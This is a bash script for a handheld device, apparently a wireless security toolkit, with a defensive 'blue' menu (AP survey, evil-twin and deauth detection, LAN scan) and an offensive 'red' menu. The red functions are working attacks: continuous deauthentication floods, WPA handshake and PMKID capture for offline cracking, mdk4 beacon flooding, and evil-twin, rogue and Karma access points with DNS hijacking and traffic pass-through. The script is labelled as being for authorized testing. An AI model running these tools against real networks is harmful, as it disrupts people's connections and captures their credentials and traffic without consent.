#!/usr/bin/env bash
# =============================================================================
#  Tunnel R.A.T. - WiFi tools (CardputerZero)   root via sudoers tunnel-rat-wifi
#  Two teams:  blue = defensive/monitoring,  red = offensive/auditing.
#  Authorized testing only.  Driven by the TUI (Blue Team / Red Team sections)
#  and the HOME folders.  Live tools run until 'q'/Ctrl-C; summaries pause.
#    tr-wifi.sh blue  survey|rogue|deauth-watch|lan|exposure|beacon-watch
#    tr-wifi.sh red   mon|recon|probes|handshake|deauth|pmkid|beacon-flood
#    tr-wifi.sh iface            -> print the WiFi interface it will use
# =============================================================================
set -u
CAPDIR=/opt/tunnel-rat/captures; mkdir -p "$CAPDIR" 2>/dev/null
pause(){ echo; printf '  --- done.  press Enter ---'; read -r _ 2>/dev/null || true; }
have(){ command -v "$1" >/dev/null 2>&1; }
need(){ have "$1" || { echo "  needs '$1' - install with:  sudo apt install $2"; pause; exit 1; }; }
ask(){ printf "  %s: " "$1" >&2; read -r REPLY 2>/dev/null; echo "$REPLY"; }

# pick a WiFi interface - prefer a USB adapter (wlan1) over onboard wlan0
wifi_if(){
  local wl pref
  wl=$(ls /sys/class/net 2>/dev/null | grep '^wlan' | sort)
  for pref in wlan1 wlan2 wlan0; do echo "$wl" | grep -qx "$pref" && { echo "$pref"; return; }; done
  echo "$wl" | head -1
}
WIFI="$(wifi_if)"; [ -n "$WIFI" ] || { echo "no WiFi interface found"; pause; exit 1; }

# does this radio do monitor mode / injection?  onboard brcmfmac usually can't.
mon_capable(){ iw phy 2>/dev/null | grep -qiA40 . && iw list 2>/dev/null | grep -qi '\* monitor'; }
MON=""                               # monitor iface name once started
start_mon(){
  mon_capable || { echo "  '$WIFI' can't do monitor mode."; echo "  Plug in a USB adapter that supports monitor/injection (Atheros/Ralink/MT7612U)."; pause; return 1; }
  # surgical: release ONLY this adapter from NetworkManager so SSH on the other
  # radio stays up. No 'airmon-ng check kill' (that would drop every interface).
  nmcli dev set "$WIFI" managed no >/dev/null 2>&1 || true
  rfkill unblock wifi >/dev/null 2>&1 || true
  if have airmon-ng; then
    MON="$(airmon-ng start "$WIFI" 2>/dev/null | sed -n 's/.*(\(mon[0-9a-z]*\)).*/\1/p;s/.*monitor mode .* on \[[a-z0-9]*\]\([a-z0-9]*\).*/\1/p' | head -1)"
    [ -n "$MON" ] || MON="$(ls /sys/class/net | grep -E "^(${WIFI}mon|mon[0-9]+)$" | head -1)"
  fi
  if [ -z "$MON" ]; then               # manual fallback (works for the RTL8811AU driver)
    ip link set "$WIFI" down 2>/dev/null
    iw dev "$WIFI" set type monitor 2>/dev/null && ip link set "$WIFI" up 2>/dev/null && MON="$WIFI"
  fi
  [ -n "$MON" ] && ip link show "$MON" >/dev/null 2>&1 || { echo "  couldn't enter monitor mode (driver may need the out-of-tree 8821au)."; nmcli dev set "$WIFI" managed yes >/dev/null 2>&1; pause; return 1; }
  echo "  monitor iface: $MON"; return 0
}
stop_mon(){
  [ -n "$MON" ] || return 0
  if have airmon-ng; then airmon-ng stop "$MON" >/dev/null 2>&1; fi
  ip link set "$MON" down 2>/dev/null; iw dev "$MON" set type managed 2>/dev/null
  ip link set "$WIFI" up 2>/dev/null
  # hand the adapter back to NetworkManager (only this one - SSH never dropped)
  nmcli dev set "$WIFI" managed yes >/dev/null 2>&1 || true
}
AP_ON=""
stop_ap(){
  [ -n "$AP_ON" ] || return 0
  pkill -f 'hostapd /tmp/tr-hostapd.conf' 2>/dev/null; pkill -f 'dnsmasq -C /tmp/tr-dnsmasq.conf' 2>/dev/null
  nft delete table ip tr_nat 2>/dev/null
  ip addr flush dev "$AP_ON" 2>/dev/null; ip link set "$AP_ON" down 2>/dev/null
  nmcli dev set "$AP_ON" managed yes 2>/dev/null || true
  AP_ON=""
}
trap 'stop_mon; stop_ap' EXIT

hr(){ printf '  %s\n' "------------------------------------------"; }
hdr(){ clear 2>/dev/null; echo; echo "  == $1 =="; echo "  iface $WIFI   (authorized testing only)"; hr; }

# ---------------------------------------------------------------- BLUE TEAM --
blue_survey(){ hdr "BLUE - AP survey (open / weak nearby)"
  local scan; scan="$(iw dev "$WIFI" scan 2>/dev/null)"
  [ -n "$scan" ] || { echo "  scan failed (need wlan up; onboard radio OK here)"; pause; return; }
  echo "$scan" | awk '
    /^BSS/{if(ss!="")show(); bss=$2; sub(/\(.*/,"",bss); ss="(hidden)"; ch="?"; enc="OPEN"; sig="?"}
    /SSID:/{s=$0; sub(/.*SSID: /,"",s); if(s!="")ss=s}
    /signal:/{sig=$2}
    /primary channel:/{ch=$NF}
    /WPA:/{if(enc=="OPEN"||enc=="WEP")enc="WPA1"}
    /RSN:/{enc="WPA2"}
    /Authentication suites: SAE/{enc="WPA3"}
    /WEP/{if(enc=="OPEN")enc="WEP"}
    function show(){w=(enc=="OPEN"||enc=="WEP"||enc=="WPA1")?" <= WEAK":""; printf "  ch%-3s %5s dBm  %-5s %-22.22s %s%s\n",ch,sig,enc,ss,bss,w}
    END{if(ss!="")show()}' | sort -k1.5 -n
  hr; echo "  WEAK = open, WEP or WPA1 - easy targets / rogue bait"; pause; }

blue_rogue(){ hdr "BLUE - rogue / evil-twin AP detector"
  echo "  same SSID seen on 2+ BSSIDs = possible evil twin:"; hr
  iw dev "$WIFI" scan 2>/dev/null | awk '
    /^BSS/{bss=$2; sub(/\(.*/,"",bss)}
    /SSID:/{s=$0; sub(/.*SSID: /,"",s); if(s!=""){map[s]=map[s] bss " "; n[s]++}}
    END{f=0; for(s in n) if(n[s]>1){f++; printf "  [!] %-24.24s x%d\n      %s\n",s,n[s],map[s]}
        if(!f)print "  none detected - no duplicate SSIDs right now"}'
  pause; }

blue_deauth_watch(){ hdr "BLUE - deauth / disassoc frame watch"
  need tshark tshark; start_mon || return
  echo "  watching for deauth(0x0c)/disassoc(0x0a) frames - q/Ctrl-C to stop"; hr
  tshark -i "$MON" -l -Y 'wlan.fc.type_subtype==0x0c || wlan.fc.type_subtype==0x0a' \
    -T fields -e frame.time -e wlan.sa -e wlan.da -e wlan.fc.type_subtype 2>/dev/null \
    | awk '{t=$1" "$2; s=$(NF-2); d=$(NF-1); print "  [deauth] "t"  "s" -> "d}'
  stop_mon; pause; }

blue_lan(){ hdr "BLUE - who's on my LAN"
  local net; net="$(ip -o -f inet addr show "$WIFI" 2>/dev/null | awk '{print $4}' | head -1)"
  [ -n "$net" ] || net="$(ip -o -f inet addr show 2>/dev/null | awk '$2!="lo"{print $4; exit}')"
  [ -n "$net" ] || { echo "  no IPv4 on $WIFI - connect to a network first"; pause; return; }
  echo "  subnet $net"; hr
  if have arp-scan; then arp-scan --interface="$(echo "$net" | grep -q ":" || ip -o route get 1.1.1.1 | awk '{print $5; exit}')" --localnet 2>/dev/null | grep -E '([0-9a-f]{2}:){5}' | sed 's/^/  /'
  else
    local base; base="$(echo "$net" | sed 's#\.[0-9]*/.*#.0/24#')"
    nmap -sn -T3 --max-parallelism 24 "$base" 2>/dev/null | awk '/Nmap scan report/{ip=$NF} /MAC Address/{print "  "ip"  "$3" "substr($0,index($0,"("))} END{}'
    ip neigh 2>/dev/null | grep -v FAILED | sed 's/^/  arp: /'
  fi
  hr; echo "  unfamiliar MACs = investigate"; pause; }

blue_exposure(){ hdr "BLUE - my own exposure"
  echo "  listening services on THIS device:"; hr
  if have ss; then ss -tulnp 2>/dev/null | awk 'NR==1||/LISTEN|UNCONN/{print "  "$0}'
  else netstat -tulnp 2>/dev/null | sed 's/^/  /'; fi
  hr; echo "  open ports a nearby attacker can reach - close what you don't need"; pause; }

blue_beacon_watch(){ hdr "BLUE - beacon-flood detector"
  need tshark tshark; start_mon || return
  echo "  counting unique SSIDs over 10s - a flood = hundreds of fake APs"; hr
  timeout 10 tshark -i "$MON" -Y 'wlan.fc.type_subtype==0x08' -T fields -e wlan.ssid 2>/dev/null \
    | sort -u > /tmp/tr-beacons.$$ 2>/dev/null
  local c; c=$(wc -l < /tmp/tr-beacons.$$ 2>/dev/null); rm -f /tmp/tr-beacons.$$
  echo "  $c distinct SSIDs in 10s"; [ "${c:-0}" -gt 80 ] && echo "  [!] likely beacon flood (mdk4-style attack nearby)" || echo "  looks normal"
  stop_mon; pause; }

# ----------------------------------------------------------------- RED TEAM --
red_mon(){ hdr "RED - monitor mode toggle"
  if ip link show | grep -qE '(mon[0-9]|'"$WIFI"'mon)'; then
    MON="$(ip link show | sed -n 's/.*: \('"$WIFI"'mon\|mon[0-9]*\):.*/\1/p' | head -1)"; stop_mon
    echo "  monitor mode OFF - $WIFI back to managed"
  else
    start_mon && echo "  monitor mode ON ($MON) - leave this screen open while you use other red tools" ; MON=""  # don't tear down on exit here
    trap - EXIT
  fi
  pause; }

red_recon(){ hdr "RED - AP + client recon (airodump)"
  need airodump-ng aircrack-ng; start_mon || return
  echo "  live AP/client list - q to stop"; hr; sleep 1
  airodump-ng "$MON" 2>/dev/null
  stop_mon; pause; }

red_probes(){ hdr "RED - probe-request sniff (who wants which SSID)"
  need tshark tshark; start_mon || return
  echo "  devices nearby revealing saved networks - q/Ctrl-C to stop"; hr
  tshark -i "$MON" -l -Y 'wlan.fc.type_subtype==0x04 && wlan.ssid!=""' \
    -T fields -e wlan.sa -e wlan.ssid 2>/dev/null | awk '{print "  "$1"  probing: "$2}'
  stop_mon; pause; }

red_handshake(){ hdr "RED - WPA handshake capture"
  need airodump-ng aircrack-ng
  printf '  target BSSID (AP MAC): '; read -r BSS
  printf '  channel: '; read -r CH
  [ -n "$BSS" ] && [ -n "$CH" ] || { echo "  need BSSID + channel (run RED recon first)"; pause; return; }
  start_mon || return
  local out="$CAPDIR/hs-$(date +%H%M%S)"
  echo "  capturing on ch$CH -> $out*.cap  (Ctrl-C when 'WPA handshake' appears top-right)"; hr; sleep 1
  ( sleep 6; aireplay-ng --deauth 4 -a "$BSS" "$MON" >/dev/null 2>&1 ) &   # one nudge to force a reconnect
  airodump-ng -c "$CH" --bssid "$BSS" -w "$out" "$MON" 2>/dev/null
  stop_mon
  echo; ls -1 "$out"*.cap 2>/dev/null | sed 's/^/  saved: /'
  echo "  crack later:  aircrack-ng -w wordlist.txt $out*.cap"; pause; }

red_deauth(){ hdr "RED - deauth a client / AP"
  need aireplay-ng aircrack-ng
  printf '  AP BSSID: '; read -r BSS
  printf '  client MAC (blank = broadcast/all): '; read -r STA
  [ -n "$BSS" ] || { echo "  need the AP BSSID"; pause; return; }
  start_mon || return
  echo "  sending deauth bursts - Ctrl-C to stop"; hr
  if [ -n "$STA" ]; then aireplay-ng --deauth 0 -a "$BSS" -c "$STA" "$MON"
  else aireplay-ng --deauth 0 -a "$BSS" "$MON"; fi
  stop_mon; pause; }

red_pmkid(){ hdr "RED - clientless PMKID capture"
  need hcxdumptool hcxdumptool; start_mon || return
  local out="$CAPDIR/pmkid-$(date +%H%M%S).pcapng"
  echo "  grabbing PMKIDs -> $out   (Ctrl-C to stop)"; hr
  hcxdumptool -i "$MON" -w "$out" --disable_deauthentication 2>/dev/null || hcxdumptool -i "$MON" -o "$out" 2>/dev/null
  stop_mon
  echo; [ -f "$out" ] && echo "  saved: $out  (convert: hcxpcapngtool -o hash.hc22000 $out)"; pause; }

red_beacon_flood(){ hdr "RED - beacon flood (fake APs)"
  need mdk4 mdk4; start_mon || return
  echo "  flooding fake SSIDs - fills nearby scanners with junk APs. Ctrl-C to stop"; hr
  mdk4 "$MON" b -g
  stop_mon; pause; }


# ----------------------------------------------- RED: Pineapple-style APs ----
ap_capable(){ iw list 2>/dev/null | grep -qiA40 'Supported interface modes' && iw list 2>/dev/null | grep -qi '\* AP$'; }
start_ap(){ # start_ap SSID CHANNEL [OPEN|NAT]
  local ssid="$1" ch="$2" mode="${3:-OPEN}" AP="$WIFI"
  ap_capable || { echo "  '$AP' can't run an AP (needs an AP-capable adapter)."; pause; return 1; }
  nmcli dev set "$AP" managed no >/dev/null 2>&1 || true
  rfkill unblock wifi >/dev/null 2>&1 || true
  ip link set "$AP" down 2>/dev/null; iw dev "$AP" set type managed 2>/dev/null
  ip addr flush dev "$AP" 2>/dev/null; ip addr add 10.0.0.1/24 dev "$AP" 2>/dev/null; ip link set "$AP" up 2>/dev/null
  cat > /tmp/tr-hostapd.conf <<CFG
interface=$AP
driver=nl80211
ssid=$ssid
hw_mode=g
channel=$ch
auth_algs=1
ignore_broadcast_ssid=0
CFG
  cat > /tmp/tr-dnsmasq.conf <<CFG
interface=$AP
bind-interfaces
dhcp-range=10.0.0.10,10.0.0.200,255.255.255.0,12h
dhcp-option=3,10.0.0.1
dhcp-option=6,10.0.0.1
address=/#/10.0.0.1
CFG
  AP_ON="$AP"
  if [ "$mode" = "NAT" ]; then       # internet pass-through for monitoring
    local UP; UP="$(ip -o route get 1.1.1.1 2>/dev/null | awk '{print $5; exit}')"
    [ -n "$UP" ] && [ "$UP" != "$AP" ] && {
      echo 1 > /proc/sys/net/ipv4/ip_forward
      nft add table ip tr_nat 2>/dev/null
      nft add chain ip tr_nat post '{ type nat hook postrouting priority 100 ; }' 2>/dev/null
      nft add rule ip tr_nat post oifname "$UP" masquerade 2>/dev/null
      echo "  pass-through: $AP -> $UP"
    } || echo "  no separate uplink found - clients get a portal only, no internet"
  fi
  dnsmasq -C /tmp/tr-dnsmasq.conf >/dev/null 2>&1 &
  setsid sh -c "hostapd /tmp/tr-hostapd.conf >/dev/null 2>&1" &
  sleep 2
  iw dev "$AP" info 2>/dev/null | grep -qi 'type AP' && echo "  AP '$ssid' up on $AP ch$ch (10.0.0.1)" || { echo "  hostapd didn't come up (driver may not support AP)."; return 1; }
  return 0
}
watch_clients(){ echo "  --- joined clients (q/Ctrl-C to tear down) ---"; hr
  while :; do
    sed -n 's/.* \([0-9.]*\) \([0-9a-f:]*\) \(.*\)/  \1  \2  \3/p' /var/lib/misc/dnsmasq.leases 2>/dev/null | sort -u
    read -t 3 -n 1 k 2>/dev/null && break
    printf '\033[H\033[2J'; echo "  AP live - $(date +%H:%M:%S)"; hr
  done; }

red_eviltwin(){ hdr "RED - Evil Twin (clone an SSID, open)"
  need hostapd hostapd; need dnsmasq dnsmasq
  local ssid ch; ssid="$(ask 'SSID to clone')"; ch="$(ask 'channel 1-11')"
  [ -n "$ssid" ] && [ -n "$ch" ] || { echo "  need SSID + channel"; pause; return; }
  echo "  tip: deauth the real AP from another radio so clients roam to you"; hr
  start_ap "$ssid" "$ch" OPEN && watch_clients; stop_ap; pause; }

red_rogueap(){ hdr "RED - Rogue AP (open + internet pass-through)"
  need hostapd hostapd; need dnsmasq dnsmasq
  local ssid ch; ssid="$(ask 'AP name (SSID)')"; ch="${ch:-6}"; ch="$(ask 'channel 1-11')"
  [ -n "$ssid" ] || { echo "  need an SSID"; pause; return; }
  start_ap "$ssid" "${ch:-6}" NAT && watch_clients; stop_ap; pause; }

red_karma(){ hdr "RED - Karma (answer every probe)"
  if command -v hostapd-mana >/dev/null 2>&1; then
    local AP="$WIFI"; nmcli dev set "$AP" managed no >/dev/null 2>&1
    cat > /tmp/tr-hostapd.conf <<CFG
interface=$AP
driver=nl80211
ssid=Free WiFi
hw_mode=g
channel=6
enable_mana=1
mana_loud=1
CFG
    AP_ON="$AP"; echo "  mana karma up on $AP - saved-network clients auto-join. q to stop"; hr
    setsid sh -c "hostapd-mana /tmp/tr-hostapd.conf 2>&1" ; stop_ap
  else
    echo "  Karma needs hostapd-mana (not stock hostapd)."
    echo "  install:  sudo apt install hostapd-mana   (or build from github.com/sensepost/hostapd-mana)"
  fi
  pause; }

red_portal(){ hdr "RED - Captive portal"
  local sc=/opt/tunnel-rat/scripts/captive-portal.sh
  if [ -x "$sc" ] || [ -f "$sc" ]; then
    echo "  launching captive-portal.sh (hostapd + splash page)"; hr; bash "$sc"
  else
    echo "  captive-portal.sh not found in /opt/tunnel-rat/scripts."
    echo "  it ships with the HUB install (hub-scripts). Run the console installer with hub-scripts present."
  fi
  pause; }

case "${1:-}|${2:-}" in
  iface*)            echo "$WIFI";;
  blue\|survey)      blue_survey;;
  blue\|rogue)       blue_rogue;;
  blue\|deauth-watch) blue_deauth_watch;;
  blue\|lan)         blue_lan;;
  blue\|exposure)    blue_exposure;;
  blue\|beacon-watch) blue_beacon_watch;;
  red\|mon)          red_mon;;
  red\|recon)        red_recon;;
  red\|probes)       red_probes;;
  red\|handshake)    red_handshake;;
  red\|deauth)       red_deauth;;
  red\|pmkid)        red_pmkid;;
  red\|beacon-flood) red_beacon_flood;;
  red\|eviltwin)     red_eviltwin;;
  red\|rogueap)      red_rogueap;;
  red\|karma)        red_karma;;
  red\|portal)       red_portal;;
  *) echo "usage: $0 blue|red <tool>   (or iface)"; exit 2;;
esac
